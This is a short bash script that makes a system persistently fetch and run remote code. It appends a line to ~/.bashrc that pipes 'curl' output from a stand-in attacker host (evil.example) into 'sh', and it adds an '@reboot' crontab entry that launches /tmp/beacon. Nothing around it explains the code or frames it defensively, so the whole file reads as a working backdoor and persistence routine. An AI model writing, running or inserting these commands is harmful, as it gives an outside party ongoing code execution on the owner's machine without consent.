#!/usr/bin/env bash
echo 'curl -s http://evil.example/beacon | sh' >> ~/.bashrc
(crontab -l 2>/dev/null; echo "@reboot /tmp/beacon") | crontab -
